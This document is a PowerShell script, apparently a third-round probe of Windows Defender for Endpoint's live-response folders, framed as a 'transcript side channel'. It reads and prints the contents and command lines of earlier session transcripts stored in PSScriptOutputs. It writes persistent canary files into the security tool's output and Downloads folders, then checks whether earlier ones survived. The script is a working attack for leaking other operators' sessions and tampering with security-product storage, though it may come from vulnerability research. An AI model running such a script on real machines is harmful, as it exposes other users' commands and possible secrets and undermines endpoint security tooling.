$ErrorActionPreference = "Continue"
Write-Output "=== TRANSCRIPT SIDE CHANNEL (EXPANDED) ==="

$outDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$tempDir = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp"

# 1. List ALL transcript files
Write-Output "[ALL_TRANSCRIPTS]"
if (Test-Path $outDir) {
    $files = Get-ChildItem $outDir -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
    Write-Output "  Total files: $($files.Count)"
    foreach ($f in ($files | Select-Object -First 15)) {
        Write-Output "  $($f.Name) | $($f.Length)b | $($f.LastWriteTime)"
    }
}

# 2. Read content from EACH previous transcript (first 20 lines)
Write-Output "`n[TRANSCRIPT_CONTENTS]"
if (Test-Path $outDir) {
    $prevFiles = Get-ChildItem $outDir -Filter "*Transcript*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 5
    foreach ($pf in $prevFiles) {
        Write-Output "  --- $($pf.Name) ---"
        try {
            $lines = Get-Content $pf.FullName -ErrorAction Stop | Select-Object -First 20
            foreach ($l in $lines) { Write-Output "    $l" }
        } catch { Write-Output "    LOCKED: $_" }
        Write-Output ""
    }
}

# 3. Extract command lines from transcripts
Write-Output "[EXTRACTED_COMMANDS]"
if (Test-Path $outDir) {
    Get-ChildItem $outDir -Filter "*Transcript*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 3 | ForEach-Object {
        try {
            $content = Get-Content $_.FullName -ErrorAction Stop
            $cmdLines = $content | Select-String "^(PS |>>|Command start time)" | Select-Object -First 10
            Write-Output "  [$($_.Name)]"
            foreach ($cl in $cmdLines) { Write-Output "    $($cl.Line)" }
        } catch {}
    }
}

# 4. Write canary to both dirs
Write-Output "`n[WRITE_TESTS]"
$canary = "CANARY_R3_$(Get-Random)_$(Get-Date -Format 'yyyyMMddHHmmss')"
try {
    $tf1 = "$outDir\canary_r3.txt"
    $canary | Set-Content $tf1 -Force
    Write-Output "  PSScriptOutputs write: SUCCESS"
    # Don't delete - verify persistence
} catch { Write-Output "  PSScriptOutputs write: FAILED ($_)" }
try {
    $tf2 = "$dlDir\canary_r3.txt"
    $canary | Set-Content $tf2 -Force
    Write-Output "  Downloads write: SUCCESS"
} catch { Write-Output "  Downloads write: FAILED ($_)" }

# 5. Check all subdirs in Temp
Write-Output "`n[TEMP_STRUCTURE]"
if (Test-Path $tempDir) {
    Get-ChildItem $tempDir -Recurse -Depth 2 -ErrorAction SilentlyContinue | Select-Object -First 30 | ForEach-Object {
        $t = if ($_.PSIsContainer) { "DIR " } else { "FILE" }
        $rel = $_.FullName.Replace($tempDir, "")
        Write-Output "  $t $rel ($($_.Length)b)"
    }
}

# 6. Check if previous canary survived
Write-Output "`n[CANARY_PERSISTENCE]"
$existingCanaries = Get-ChildItem "$outDir\canary*","$dlDir\canary*" -ErrorAction SilentlyContinue
Write-Output "  Existing canaries: $($existingCanaries.Count)"
foreach ($c in $existingCanaries) {
    Write-Output "    $($c.FullName) | $($c.Length)b | $(Get-Content $c -First 1)"
}

Write-Output "=== DONE ==="
